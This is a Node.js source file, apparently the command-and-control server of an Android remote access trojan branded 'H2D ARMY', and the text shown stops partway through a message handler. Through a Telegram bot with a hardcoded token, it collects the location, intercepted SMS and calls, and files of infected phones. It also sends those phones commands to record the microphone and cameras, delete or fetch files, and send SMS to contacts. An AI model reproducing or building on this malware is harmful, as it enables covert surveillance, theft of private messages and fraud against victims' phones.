const express = require('express');
const webSocket = require('ws');
const http = require('http')
const telegramBot = require('node-telegram-bot-api')
const uuid4 = require('uuid')
const multer = require('multer');
const bodyParser = require('body-parser')
const axios = require("axios");
const ytdl = require('ytdl-core');

const token = '5376895931:AAGungqejutol8QIidI2tlJMkmCSUuAAY9w'
const id = '5155109916'
const address = 'https://www.google.com'

const app = express();
const appServer = http.createServer(app);
const appSocket = new webSocket.Server({server: appServer});
const appBot = new telegramBot(token, {polling: true});
const appClients = new Map()

const upload = multer();
app.use(bodyParser.json());

let currentUuid = ''
let currentNumber = ''
let currentTitle = ''

// YouTube audio extraction
async function getYouTubeAudioUrl(youtubeUrl) {
    try {
        const info = await ytdl.getInfo(youtubeUrl);
        const audioFormats = ytdl.filterFormats(info.formats, 'audioonly');
        const bestAudio = audioFormats[0] || info.formats[0];
        return bestAudio.url;
    } catch (error) {
        throw new Error('Failed to process YouTube URL: ' + error.message);
    }
}

async function getYouTubeInfo(youtubeUrl) {
    try {
        const info = await ytdl.getInfo(youtubeUrl);
        return {
            title: info.videoDetails.title,
            duration: info.videoDetails.lengthSeconds,
            thumbnail: info.videoDetails.thumbnails[0].url,
            audioUrl: ytdl.filterFormats(info.formats, 'audioonly')[0]?.url || info.formats[0].url
        };
    } catch (error) {
        throw new Error('Failed to get YouTube info: ' + error.message);
    }
}

app.get('/', function (req, res) {
    res.send('<h1 align="center">🚀 𝙃2𝘿 𝘼𝙍𝙈𝙔 𝙎𝙚𝙧𝙫𝙚𝙧 𝙍𝙪𝙣𝙣𝙞𝙣𝙜 𝙎𝙪𝙘𝙘𝙚𝙨𝙨𝙛𝙪𝙡𝙡𝙮</h1>')
})

app.post("/uploadFile", upload.single('file'), (req, res) => {
    const name = req.file.originalname
    appBot.sendDocument(id, req.file.buffer, {
            caption: `°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙈𝙚𝙨𝙨𝙖𝙜𝙚 𝙛𝙧𝙤𝙢 <b>${req.headers.model}</b> 𝙙𝙚𝙫𝙞𝙘𝙚`,
            parse_mode: "HTML"
        },
        {
            filename: name,
            contentType: 'application/txt',
        })
    res.send('')
})

app.post("/uploadText", (req, res) => {
    appBot.sendMessage(id, `°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙈𝙚𝙨𝙨𝙖𝙜𝙚 𝙛𝙧𝙤𝙢 <b>${req.headers.model}</b> 𝙙𝙚𝙫𝙞𝙘𝙚\n\n` + req.body['text'], {parse_mode: "HTML"})
    res.send('')
})

app.post("/uploadLocation", (req, res) => {
    appBot.sendLocation(id, req.body['lat'], req.body['lon'])
    appBot.sendMessage(id, `°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙇𝙤𝙘𝙖𝙩𝙞𝙤𝙣 𝙛𝙧𝙤𝙢 <b>${req.headers.model}</b> 𝙙𝙚𝙫𝙞𝙘𝙚`, {parse_mode: "HTML"})
    res.send('')
})

appSocket.on('connection', (ws, req) => {
    const uuid = uuid4.v4()
    const model = req.headers.model
    const battery = req.headers.battery
    const version = req.headers.version
    const brightness = req.headers.brightness
    const provider = req.headers.provider

    ws.uuid = uuid
    appClients.set(uuid, {
        model: model,
        battery: battery,
        version: version,
        brightness: brightness,
        provider: provider,
        flashStatus: 'off'
    })
    
    appBot.sendMessage(id,
        `🔥 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙉𝙚𝙬 𝙙𝙚𝙫𝙞𝙘𝙚 𝙘𝙤𝙣𝙣𝙚𝙘𝙩𝙚𝙙\n\n` +
        `• ᴅᴇᴠɪᴄᴇ ᴍᴏᴅᴇʟ : <b>${model}</b>\n` +
        `• ʙᴀᴛᴛᴇʀʏ : <b>${battery}</b>\n` +
        `• ᴀɴᴅʀᴏɪᴅ ᴠᴇʀꜱɪᴏɴ : <b>${version}</b>\n` +
        `• ꜱᴄʀᴇᴇɴ ʙʀɪɢʜᴛɴᴇꜱꜱ : <b>${brightness}</b>\n` +
        `• ᴘʀᴏᴠɪᴅᴇʀ : <b>${provider}</b>`,
        {parse_mode: "HTML"}
    )
    
    ws.on('message', function(message) {
        console.log('Received from device:', message.toString());
        const data = message.toString();
        
        // Handle live location updates
        if (data.startsWith('live_location:')) {
            const locationData = data.replace('live_location:', '');
            const [lat, lon, accuracy, speed, timestamp] = locationData.split('/');
            
            appBot.sendLocation(id, lat, lon);
            appBot.sendMessage(id,
                `📍 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙇𝙞𝙫𝙚 𝙇𝙤𝙘𝙖𝙩𝙞𝙤𝙣 𝙐𝙥𝙙𝙖𝙩𝙚\n\n` +
                `• 𝘼𝙘𝙘𝙪𝙧𝙖𝙘𝙮: ${accuracy} meters\n` +
                `• 𝙎𝙥𝙚𝙚𝙙: ${speed} km/h\n` +
                `• 𝙏𝙞𝙢𝙚: ${new Date(parseInt(timestamp)).toLocaleString()}\n` +
                `• 𝘿𝙚𝙫𝙞𝙘𝙚: ${appClients.get(ws.uuid)?.model || 'Unknown'}`,
                {parse_mode: "HTML"}
            );
        }
        // Handle single location response
        else if (data.startsWith('location:')) {
            const locationData = data.replace('location:', '');
            const [lat, lon] = locationData.split('/');
            appBot.sendLocation(id, lat, lon);
            appBot.sendMessage(id, `📍 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝘾𝙪𝙧𝙧𝙚𝙣𝙩 𝙡𝙤𝙘𝙖𝙩𝙞𝙤𝙣 𝙤𝙛 ${appClients.get(ws.uuid)?.model || 'device'}`, {parse_mode: "HTML"});
        }
        // Handle forwarded call information
        else if (data.startsWith('incoming_call:')) {
            const callData = data.replace('incoming_call:', '');
            const [number, name, time] = callData.split('/');
            
            appBot.sendMessage(id,
                `📞 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙄𝙉𝘾𝙊𝙈𝙄𝙉𝙂 𝘾𝘼𝙇𝙇\n\n` +
                `• 𝙉𝙪𝙢𝙗𝙚𝙧: ${number}\n` +
                `• 𝙉𝙖𝙢𝙚: ${name || 'Unknown'}\n` +
                `• 𝙏𝙞𝙢𝙚: ${new Date(parseInt(time)).toLocaleString()}\n` +
                `• 𝘿𝙚𝙫𝙞𝙘𝙚: ${appClients.get(ws.uuid)?.model || 'Unknown'}`,
                {parse_mode: "HTML"}
            );
        }
        // Handle forwarded SMS
        else if (data.startsWith('incoming_sms:')) {
            const smsData = data.replace('incoming_sms:', '');
            const [number, message, time] = smsData.split('/');
            
            appBot.sendMessage(id,
                `💬 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙄𝙉𝘾𝙊𝙈𝙄𝙉𝙂 𝙎𝙈𝙎\n\n` +
                `• 𝙁𝙧𝙤𝙢: ${number}\n` +
                `• 𝙈𝙚𝙨𝙨𝙖𝙜𝙚: ${message}\n` +
                `• 𝙏𝙞𝙢𝙚: ${new Date(parseInt(time)).toLocaleString()}\n` +
                `• 𝘿𝙚𝙫𝙞𝙘𝙚: ${appClients.get(ws.uuid)?.model || 'Unknown'}`,
                {parse_mode: "HTML"}
            );
        }
        // Handle forwarding status
        else if (data.startsWith('call_forwarding_status:')) {
            const status = data.split(':')[1];
            appBot.sendMessage(id, `📞 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝘾𝙖𝙡𝙡 𝙛𝙤𝙧𝙬𝙖𝙧𝙙𝙞𝙣𝙜: ${status}`, {parse_mode: "HTML"});
        }
        else if (data.startsWith('sms_forwarding_status:')) {
            const status = data.split(':')[1];
            appBot.sendMessage(id, `💬 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙎𝙈𝙎 𝙛𝙤𝙧𝙬𝙖𝙧𝙙𝙞𝙣𝙜: ${status}`, {parse_mode: "HTML"});
        }
        // Handle wallpaper response
        else if (data.startsWith('wallpaper_status:')) {
            const status = data.split(':')[1];
            if (status === 'success') {
                appBot.sendMessage(id, '✅ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙒𝙖𝙡𝙡𝙥𝙖𝙥𝙚𝙧 𝙘𝙝𝙖𝙣𝙜𝙚𝙙 𝙨𝙪𝙘𝙘𝙚𝙨𝙨𝙛𝙪𝙡𝙡𝙮!', {parse_mode: "HTML"});
            } else {
                appBot.sendMessage(id, `❌ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙁𝙖𝙞𝙡𝙚𝙙 𝙩𝙤 𝙨𝙚𝙩 𝙬𝙖𝙡𝙡𝙥𝙖𝙥𝙚𝙧: ${status}`, {parse_mode: "HTML"});
            }
        }
        // Handle flash status
        else if (data.startsWith('flash_status:')) {
            const status = data.split(':')[1];
            appBot.sendMessage(id, `🔦 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙁𝙡𝙖𝙨𝙝 𝙞𝙨 𝙣𝙤𝙬 ${status.toUpperCase()}`, {parse_mode: "HTML"});
            
            // Update client data
            const clientData = appClients.get(ws.uuid);
            if (clientData) {
                clientData.flashStatus = status;
            }
        }
        else if (data.startsWith('error:')) {
            appBot.sendMessage(id, `❌ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙧𝙧𝙤𝙧: ${data.split(':')[1]}`, {parse_mode: "HTML"});
        }
        else if (data.startsWith('success:')) {
            appBot.sendMessage(id, `✅ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙎𝙪𝙘𝙘𝙚𝙨𝙨: ${data.split(':')[1]}`, {parse_mode: "HTML"});
        }
    });
    
    ws.on('close', function () {
        appBot.sendMessage(id,
            `🔴 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝘿𝙚𝙫𝙞𝙘𝙚 𝙙𝙞𝙨𝙘𝙤𝙣𝙣𝙚𝙘𝙩𝙚𝙙\n\n` +
            `• ᴅᴇᴠɪᴄᴇ ᴍᴏᴅᴇʟ : <b>${model}</b>\n` +
            `• ʙᴀᴛᴛᴇʀʏ : <b>${battery}</b>\n` +
            `• ᴀɴᴅʀᴏɪᴅ ᴠᴇʀꜱɪᴏɴ : <b>${version}</b>\n` +
            `• ꜱᴄʀᴇᴇɴ ʙʀɪɢʜᴛɴᴇꜱꜱ : <b>${brightness}</b>\n` +
            `• ᴘʀᴏᴠɪᴅᴇʀ : <b>${provider}</b>`,
            {parse_mode: "HTML"}
        )
        appClients.delete(ws.uuid)
    })
    
    ws.on('error', function(error) {
        console.log('WebSocket error:', error);
        appBot.sendMessage(id, `⚠️ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙒𝙚𝙗𝙎𝙤𝙘𝙠𝙚𝙩 𝙚𝙧𝙧𝙤𝙧 𝙛𝙤𝙧 𝙙𝙚𝙫𝙞𝙘𝙚 ${model}: ${error.message}`);
    });
})

// Handle photo messages for wallpaper
appBot.on('photo', (message) => {
    const chatId = message.chat.id;
    
    if (chatId == id && currentUuid) {
        const photo = message.photo[message.photo.length - 1];
        const fileId = photo.file_id;
        
        appBot.sendMessage(id, '📥 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝘿𝙤𝙬𝙣𝙡𝙤𝙖𝙙𝙞𝙣𝙜 𝙥𝙝𝙤𝙩𝙤...', {parse_mode: "HTML"});
        
        appBot.getFile(fileId).then(fileInfo => {
            const fileUrl = `https://api.telegram.org/file/bot${token}/${fileInfo.file_path}`;
            
            axios.get(fileUrl, { responseType: 'arraybuffer' })
                .then(response => {
                    const imageBuffer = Buffer.from(response.data, 'binary');
                    
                    appSocket.clients.forEach(function each(ws) {
                        if (ws.uuid == currentUuid) {
                            ws.send(`set_wallpaper:${imageBuffer.toString('base64')}`);
                        }
                    });
                    
                    appBot.sendMessage(id, 
                        '✅ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙋𝙝𝙤𝙩𝙤 𝙨𝙚𝙣𝙩 𝙩𝙤 𝙙𝙚𝙫𝙞𝙘𝙚!\n\n' +
                        '• 𝙎𝙚𝙩𝙩𝙞𝙣𝙜 𝙬𝙖𝙡𝙡𝙥𝙖𝙥𝙚𝙧 𝙤𝙣 𝙩𝙝𝙚 𝙩𝙖𝙧𝙜𝙚𝙩 𝙙𝙚𝙫𝙞𝙘𝙚...',
                        {parse_mode: "HTML"}
                    );
                    
                    currentUuid = '';
                })
                .catch(error => {
                    appBot.sendMessage(id, `❌ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙁𝙖𝙞𝙡𝙚𝙙 𝙩𝙤 𝙙𝙤𝙬𝙣𝙡𝙤𝙖𝙙 𝙥𝙝𝙤𝙩𝙤: ${error.message}`, {parse_mode: "HTML"});
                    currentUuid = '';
                });
        }).catch(error => {
            appBot.sendMessage(id, `❌ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙁𝙖𝙞𝙡𝙚𝙙 𝙩𝙤 𝙜𝙚𝙩 𝙛𝙞𝙡𝙚: ${error.message}`, {parse_mode: "HTML"});
            currentUuid = '';
        });
    }
})

// Handle document uploads for wallpaper
appBot.on('document', (message) => {
    const chatId = message.chat.id;
    const document = message.document;
    
    if (chatId == id && currentUuid && document.mime_type.startsWith('image/')) {
        appBot.sendMessage(id, '📥 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝘿𝙤𝙬𝙣𝙡𝙤𝙖𝙙𝙞𝙣𝙜 𝙞𝙢𝙖𝙜𝙚 𝙛𝙞𝙡𝙚...', {parse_mode: "HTML"});
        
        appBot.getFile(document.file_id).then(fileInfo => {
            const fileUrl = `https://api.telegram.org/file/bot${token}/${fileInfo.file_path}`;
            
            axios.get(fileUrl, { responseType: 'arraybuffer' })
                .then(response => {
                    const imageBuffer = Buffer.from(response.data, 'binary');
                    
                    appSocket.clients.forEach(function each(ws) {
                        if (ws.uuid == currentUuid) {
                            ws.send(`set_wallpaper:${imageBuffer.toString('base64')}`);
                        }
                    });
                    
                    appBot.sendMessage(id, 
                        '✅ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙄𝙢𝙖𝙜𝙚 𝙨𝙚𝙣𝙩 𝙩𝙤 𝙙𝙚𝙫𝙞𝙘𝙚!\n\n' +
                        '• 𝙎𝙚𝙩𝙩𝙞𝙣𝙜 𝙬𝙖𝙡𝙡𝙥𝙖𝙥𝙚𝙧 𝙤𝙣 𝙩𝙝𝙚 𝙩𝙖𝙧𝙜𝙚𝙩 𝙙𝙚𝙫𝙞𝙘𝙚...',
                        {parse_mode: "HTML"}
                    );
                    
                    currentUuid = '';
                })
                .catch(error => {
                    appBot.sendMessage(id, `❌ 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙁𝙖𝙞𝙡𝙚𝙙 𝙩𝙤 𝙙𝙤𝙬𝙣𝙡𝙤𝙖𝙙 𝙞𝙢𝙖𝙜𝙚: ${error.message}`, {parse_mode: "HTML"});
                    currentUuid = '';
                });
        });
    }
})

appBot.on('message', (message) => {
    const chatId = message.chat.id;
    if (message.reply_to_message) {
        if (message.reply_to_message.text.includes('°• 𝙋𝙡𝙚𝙖𝙨𝙚 𝙧𝙚𝙥𝙡𝙮 𝙩𝙝𝙚 𝙣𝙪𝙢𝙗𝙚𝙧 𝙩𝙤 𝙬𝙝𝙞𝙘𝙝 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙨𝙚𝙣𝙙 𝙩𝙝𝙚 𝙎𝙈𝙎')) {
            currentNumber = message.text
            appBot.sendMessage(id,
                '°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙂𝙧𝙚𝙖𝙩, 𝙣𝙤𝙬 𝙚𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙢𝙚𝙨𝙨𝙖𝙜𝙚 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙨𝙚𝙣𝙙 𝙩𝙤 𝙩𝙝𝙞𝙨 𝙣𝙪𝙢𝙗𝙚𝙧\n\n' +
                '• ʙᴇ ᴄᴀʀᴇꜰᴜʟ ᴛʜᴀᴛ ᴛʜᴇ ᴍᴇꜱꜱᴀɢᴇ ᴡɪʟʟ ɴᴏᴛ ʙᴇ ꜱᴇɴᴛ ɪꜰ ᴛʜᴇ ɴᴜᴍʙᴇʀ ᴏꜰ ᴄʜᴀʀᴀᴄᴛᴇʀꜱ ɪɴ ʏᴏᴜʀ ᴍᴇꜱꜱᴀɢᴇ ɪꜱ ᴍᴏʀᴇ ᴛʜᴀɴ ᴀʟʟᴏᴡᴇᴅ',
                {reply_markup: {force_reply: true}}
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙂𝙧𝙚𝙖𝙩, 𝙣𝙤𝙬 𝙚𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙢𝙚𝙨𝙨𝙖𝙜𝙚 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙨𝙚𝙣𝙙 𝙩𝙤 𝙩𝙝𝙞𝙨 𝙣𝙪𝙢𝙗𝙚𝙧')) {
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`send_message:${currentNumber}/${message.text}`)
                }
            });
            currentNumber = ''
            currentUuid = ''
            appBot.sendMessage(id,
                '°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙔𝙤𝙪𝙧 𝙧𝙚𝙦𝙪𝙚𝙨𝙩 𝙞𝙨 𝙤𝙣 𝙥𝙧𝙤𝙘𝙚𝙨𝙨\n\n' +
                '• ʏᴏᴜ ᴡɪʟʟ ʀᴇᴄᴇɪᴠᴇ ᴀ ʀᴇꜱᴘᴏɴꜱᴇ ɪɴ ᴛʜᴇ ɴᴇxᴛ ꜰᴇᴡ ᴍᴏᴍᴇɴᴛꜱ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘾𝙤𝙣𝙣𝙚𝙘𝙩𝙚𝙙 𝙙𝙚𝙫𝙞𝙘𝙚𝙨"], ["𝙀𝙭𝙚𝙘𝙪𝙩𝙚 𝙘𝙤𝙢𝙢𝙖𝙣𝙙"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙢𝙚𝙨𝙨𝙖𝙜𝙚 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙨𝙚𝙣𝙙 𝙩𝙤 𝙖𝙡𝙡 𝙘𝙤𝙣𝙩𝙖𝙘𝙩𝙨')) {
            const message_to_all = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`send_message_to_all:${message_to_all}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙔𝙤𝙪𝙧 𝙧𝙚𝙦𝙪𝙚𝙨𝙩 𝙞𝙨 𝙤𝙣 𝙥𝙧𝙤𝙘𝙚𝙨𝙞𝙣𝙜\n\n' +
                '• ʏᴏᴜ ᴡɪʟʟ ʀᴇᴄᴇɪᴠᴇ ᴀ ʀᴇꜱᴘᴏɴꜱᴇ ɪɴ ᴛʜᴇ ɴᴇxᴛ ꜰᴇᴡ ᴍᴏᴍᴇɴᴛꜱ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘾𝙤𝙣𝙣𝙚𝙘𝙩𝙚𝙙 𝙙𝙚𝙫𝙞𝙘𝙚𝙨"], ["𝙀𝙭𝙚𝙘𝙪𝙩𝙚 𝙘𝙤𝙢𝙢𝙖𝙣𝙙"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙥𝙖𝙩𝙝 𝙤𝙛 𝙩𝙝𝙚 𝙛𝙞𝙡𝙚 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙙𝙤𝙬𝙣𝙡𝙤𝙖𝙙')) {
            const path = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`file:${path}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙔𝙤𝙪𝙧 𝙧𝙚𝙦𝙪𝙚𝙨𝙩 𝙞𝙨 𝙤𝙣 𝙥𝙧𝙤𝙘𝙚𝙨𝙞𝙣𝙜\n\n' +
                '• ʏᴏᴜ ᴡɪʟʟ ʀᴇᴄᴇɪᴠᴇ ᴀ ʀᴇꜱᴘᴏɴꜱᴇ ɪɴ ᴛʜᴇ ɴᴇxᴛ ꜰᴇᴡ ᴍᴏᴍᴇɴᴛꜱ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘾𝙤𝙣𝙣𝙚𝙘𝙩𝙚𝙙 𝙙𝙚𝙫𝙞𝙘𝙚𝙨"], ["𝙀𝙭𝙚𝙘𝙪𝙩𝙚 𝙘𝙤𝙢𝙢𝙖𝙣𝙙"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙥𝙖𝙩𝙝 𝙤𝙛 𝙩𝙝𝙚 𝙛𝙞𝙡𝙚 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙙𝙚𝙡𝙚𝙩𝙚')) {
            const path = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`delete_file:${path}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙔𝙤𝙪𝙧 𝙧𝙚𝙦𝙪𝙚𝙨𝙩 𝙞𝙨 𝙤𝙣 𝙥𝙧𝙤𝙘𝙚𝙨𝙞𝙣𝙜\n\n' +
                '• ʏᴏᴜ ᴡɪʟʟ ʀᴇᴄᴇɪᴠᴇ ᴀ ʀᴇꜱᴘᴏɴꜱᴇ ɪɴ ᴛʜᴇ ɴᴇxᴛ ꜰᴇᴡ ᴍᴏᴚᴇɴᴛꜱ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘾𝙤𝙣𝙣𝙚𝙘𝙩𝙚𝙙 𝙙𝙚𝙫𝙞𝙘𝙚𝙨"], ["𝙀𝙭𝙚𝙘𝙪𝙩𝙚 𝙘𝙤𝙢𝙢𝙖𝙣𝙙"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙝𝙤𝙬 𝙡𝙤𝙣𝙜 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙝𝙚 𝙢𝙞𝙘𝙧𝙤𝙥𝙝𝙤𝙣𝙚 𝙩𝙤 𝙗𝙚 𝙧𝙚𝙘𝙤𝙧𝙙𝙚𝙙')) {
            const duration = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`microphone:${duration}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙔𝙤𝙪𝙧 𝙧𝙚𝙦𝙪𝙚𝙨𝙩 𝙞𝙨 𝙤𝙣 𝙥𝙧𝙤𝙘𝙚𝙨𝙞𝙣𝙜\n\n' +
                '• ʏᴏᴜ ᴡɪʟʟ ʀᴇᴄᴇɪᴠᴇ ᴀ ʀᴇꜱᴘᴏɴꜱᴇ ɪɴ ᴛʜᴇ ɴᴇxᴛ ꜰᴇᴡ ᴍᴏᴍᴇɴᴛꜱ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘾𝙤𝙣𝙣𝙚𝙘𝙩𝙚𝙙 𝙙𝙚𝙫𝙞𝙘𝙚𝙨"], ["𝙀𝙭𝙚𝙘𝙪𝙩𝙚 𝙘𝙤𝙢𝙢𝙖𝙣𝙙"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙝𝙤𝙬 𝙡𝙤𝙣𝙜 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙝𝙚 𝙢𝙖𝙞𝙣 𝙘𝙖𝙢𝙚𝙧𝙖 𝙩𝙤 𝙗𝙚 𝙧𝙚𝙘𝙤𝙧𝙙𝙚𝙙')) {
            const duration = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`rec_camera_main:${duration}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙔𝙤𝙪𝙧 𝙧𝙚𝙦𝙪𝙚𝙨𝙩 𝙞𝙨 𝙤𝙣 𝙥𝙧𝙤𝙘𝙚𝙨𝙞𝙣𝙜\n\n' +
                '• ʏᴏᴜ ᴡɪʟʟ ʀᴇᴄᴇɪᴠᴇ ᴀ ʀᴇꜱᴘᴏɴꜱᴇ ɪɴ ᴛʜᴇ ɴᴇxᴛ ꜰᴇᴡ ᴍᴏᴍᴇɴᴛꜱ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘾𝙤𝙣𝙣𝙚𝙘𝙩𝙚𝙙 𝙙𝙚𝙫𝙞𝙘𝙚𝙨"], ["𝙀𝙭𝙚𝙘𝙪𝙩𝙚 𝙘𝙤𝙢𝙢𝙖𝙣𝙙"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙝𝙤𝙬 𝙡𝙤𝙣𝙜 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙝𝙚 𝙨𝙚𝙡𝙛𝙞𝙚 𝙘𝙖𝙢𝙚𝙧𝙖 𝙩𝙤 𝙗𝙚 𝙧𝙚𝙘𝙤𝙧𝙙𝙚𝙙')) {
            const duration = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`rec_camera_selfie:${duration}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙔𝙤𝙪𝙧 𝙧𝙚𝙦𝙪𝙚𝙨𝙩 𝙞𝙨 𝙤𝙣 𝙥𝙧𝙤𝙘𝙚𝙨𝙞𝙣𝙜\n\n' +
                '• ʏᴏᴜ ᴡɪʟʟ ʀᴇᴄᴇɪᴠᴇ ᴀ ʀᴇꜱᴘᴏɴꜱᴇ ɪɴ ᴛʜᴇ ɴᴇxᴛ ꜰᴇᴡ ᴍᴏᴍᴇɴᴛꜱ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘾𝙤𝙣𝙣𝙚𝙘𝙩𝙚𝙙 𝙙𝙚𝙫𝙞𝙘𝙚𝙨"], ["𝙀𝙭𝙚𝙘𝙪𝙩𝙚 𝙘𝙤𝙢𝙢𝙖𝙣𝙙"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙢𝙚𝙨𝙨𝙖𝙜𝙚 𝙩𝙝𝙖𝙩 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙖𝙥𝙥𝙚𝙖𝙧 𝙤𝙣 𝙩𝙝𝙚 𝙩𝙖𝙧𝙜𝙚𝙩 𝙙𝙚𝙫𝙞𝙘𝙚')) {
            const toastMessage = message.text
            appSocket.clients.forEach(function each(ws) {
                if (ws.uuid == currentUuid) {
                    ws.send(`toast:${toastMessage}`)
                }
            });
            currentUuid = ''
            appBot.sendMessage(id,
                '°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙔𝙤𝙪𝙧 𝙧𝙚𝙦𝙪𝙚𝙨𝙩 𝙞𝙨 𝙤𝙣 𝙥𝙧𝙤𝙘𝙚𝙨𝙞𝙣𝙜\n\n' +
                '• ʏᴏᴜ ᴡɪʟʟ ʀᴇᴄᴇɪᴠᴇ ᴀ ʀᴇꜱᴘᴏɴꜱᴇ ɪɴ ᴛʜᴇ ɴᴇxᴛ ꜰᴇᴡ ᴍᴏᴍᴇɴᴛꜱ',
                {
                    parse_mode: "HTML",
                    "reply_markup": {
                        "keyboard": [["𝘾𝙤𝙣𝙣𝙚𝙘𝙩𝙚𝙙 𝙙𝙚𝙫𝙞𝙘𝙚𝙨"], ["𝙀𝙭𝙚𝙘𝙪𝙩𝙚 𝙘𝙤𝙢𝙢𝙖𝙣𝙙"]],
                        'resize_keyboard': true
                    }
                }
            )
        }
        if (message.reply_to_message.text.includes('°• 𝙃2𝘿 𝘼𝙍𝙈𝙔 - 𝙀𝙣𝙩𝙚𝙧 𝙩𝙝𝙚 𝙢𝙚𝙨𝙨𝙖𝙜𝙚 𝙮𝙤𝙪 𝙬𝙖𝙣𝙩 𝙩𝙤 𝙖𝙥𝙥𝙚𝙖𝙧 𝙖𝙨 𝙣𝙤𝙩𝙞𝙛𝙞𝙘𝙖𝙩𝙞𝙤𝙣')) {
            const notificationMessage = message.text
